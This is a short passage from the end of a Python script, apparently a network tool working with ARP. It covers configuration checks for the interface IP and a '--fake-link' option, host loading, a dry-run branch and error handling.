            if not site["my_ip"]:
                ip = iface_ipv4(site["iface"])
                if not ip:
                    raise ArpError("cannot read an IPv4 address on %s; set my_ip"
                                   % site["iface"])
                site["my_ip"] = ip
            if args.fake_link and not args.hosts:
                raise ArpError("--fake-link needs --hosts (no live scan)")
        hosts = load_hosts(args, site)
        if args.dry_run:
            return dry_run(site, hosts, args)
        return run(site, hosts, args)
    except ArpError as e:
        print("[arp] error: %s" % e, flush=True)
        return 2


if __name__ == "__main__":
    sys.exit(main())
